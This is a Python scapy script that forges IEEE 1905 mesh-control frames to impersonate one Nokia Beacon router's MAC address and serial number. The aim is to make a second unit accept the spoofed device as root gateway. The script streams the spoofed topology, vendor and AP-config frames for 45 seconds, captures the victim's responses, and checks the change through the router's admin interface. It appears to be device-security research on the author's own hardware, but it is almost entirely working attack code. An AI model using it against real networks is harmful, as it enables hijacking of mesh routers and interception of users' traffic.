"""ISOLATED '195 onboards 193': claim root = 195's real MAC + real serial ALCLB2A55934,
BSGS OUI 0b:01:97, on the PC segment while 193 is unplugged from main net. If 193 shares the
BSGS operator prekey with 195, it elects 195 as RGW and flips to client (is_rgwSerialNo->195's).
Capture 193's reaction + live 18.1 read."""
import os, sys, struct, time, datetime
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
os.environ.setdefault("ProgramFiles(x86)", r"C:\Program Files (x86)")
os.environ["PATH"] = r"C:\Program Files\Npcap\W64;" + os.environ.get("PATH", "")
sys.path.insert(0, os.getcwd())
from scapy.all import conf, Ether, Raw, sendp, sniff
from scapy.utils import wrpcap

names = list(conf.ifaces)
guid = next((n for n in names if conf.ifaces[n].name == "Ethernet 4"), None)
iobj = conf.ifaces[guid]; tf = iobj.name
def h2b(m): return bytes.fromhex(m.replace(":", ""))
MCAST = "MAC_03"
M193 = "MAC_17"; M195 = "MAC_24"
S195 = "ALCLB2A55934"; S193 = "ALCLB2B28282"
BSGS = bytes.fromhex("0b0197")
CAP  = bytes.fromhex("0d0001000e00010080000201018100020100b300010200000000000000")
print("iface", tf, "| root-claim serial", S195, "(195's)")

def m1(mtype, mid, fid, flags=0x80):
    return struct.pack(">BH H B B", 0, mtype, mid & 0xFFFF, fid, flags)

# root = 195: source MAC = 195, BSGS vendor claims 195's serial; topology lists 193 as a child node
def f_apcfg_search():
    return m1(0x0007, 0x5A00, 0, 0xc0) + b"\xc0\x01\x00" + b"\x06" + h2b(M193) + CAP
def f_topo_193child():
    # 195 advertising a topology: node 193 attached, 195 is the root (lower fid)
    return m1(0x0000, 0x5B00, 0) + b"\xc0\x01\x00" + b"\x06" + h2b(M193) + CAP
def f_bsgs_195root():
    # BSGS vendor: OUI 0b:01:97 + 195 MAC + serial 195 (12B)  [root = 195]
    return m1(0x0004, 0x5C00, 0) + BSGS + h2b(M195) + b"\x00\x00\x00\x0c" + S195.encode()

payloads = [f_apcfg_search(), f_topo_193child(), f_bsgs_195root()]
print("\n== spoof stream 45s: root=195 (isolated) ==")
t_end = time.time() + 45; n = 0
while time.time() < t_end:
    for raw in payloads:
        sendp(Ether(src=h2b(M195), dst=MCAST) / Raw(raw), iface=tf, verbose=False); n += 1
        sendp(Ether(src=h2b(M195), dst=M193) / Raw(raw), iface=tf, verbose=False); n += 1
    time.sleep(0.2)
print("sent:", n)

ts = datetime.datetime.now().strftime("%H%M%S")
outf = os.path.join(os.getcwd(), "out", "pc193_iso195_%s.pcap" % ts)
print("\n== 40s reaction capture ==")
pk = sniff(iface=tf, timeout=40, count=2000)
wrpcap(outf, pk)
print("captured", len(pk), "->", outf)
MT = {0:"TOPO_DISC",1:"TOPO_NOTIF",2:"TOPO_QUERY",3:"TOPO_RESP",4:"VENDOR",5:"LMQ",6:"LMR",7:"APCFG_SRCH",8:"APCFG_RESP"}
c_flip = c_addr = c_apply = 0
for p in pk:
    r = bytes(p)
    if len(r) < 16 or r[12:14].hex() != "893a": continue
    src = p[Ether].src.lower(); body = r[14:]
    mt = struct.unpack(">H", body[1:3])[0]
    has195s = S195.encode() in r
    if src == M193 and has195s: c_flip += 1
    if src == M193 and p[Ether].dst.lower().startswith("e4:54"): c_addr += 1
    if src == M193 and mt == 8: c_apply += 1
print("193 frames carrying 195's serial (repoint to 195):", c_flip)
print("193 frames addressing PC:", c_addr)
print("193 APCFG_RESPONSE:", c_apply)
shown = 0
for p in pk:
    r = bytes(p)
    if len(r) < 16 or r[12:14].hex() != "893a": continue
    if p[Ether].src.lower() != M193: continue
    body = r[14:]
    if struct.unpack(">H", body[1:3])[0] in (0,4):
        print("  193 %s:" % MT.get(struct.unpack('>H',body[1:3])[0]), " ".join("%02x"%x for x in body[:44]))
        shown += 1
        if shown >= 4: break

print("\n== 193 UI @18.1 live (the flip check) ==")
from nokia_beacon2 import Beacon2
PASS = os.environ.get("NOKIA_PASS", "__NOKIA_UI_PASS__")
try:
    nn = Beacon2("192.168.18.1", "admin", PASS)
    if nn.login():
        print("workMode:", nn.get("whw_beacon_mode_app_status_web_app.cgi?getWorkMode").get("workMode"))
        ms = nn.get("mesh_status_web_app.cgi")
        print("root_info:", ms.get("root_info"))
        print("is_rgwSerialNo:", ms.get("is_rgwSerialNo"))
        print("beacons:", ms.get("beacon_detail"), "entries:", ms.get("beaconEntries"))
    else:
        print("18.1 login FAILED")
except Exception as ex:
    print("18.1 unreachable:", str(ex)[:70])
print("DONE")


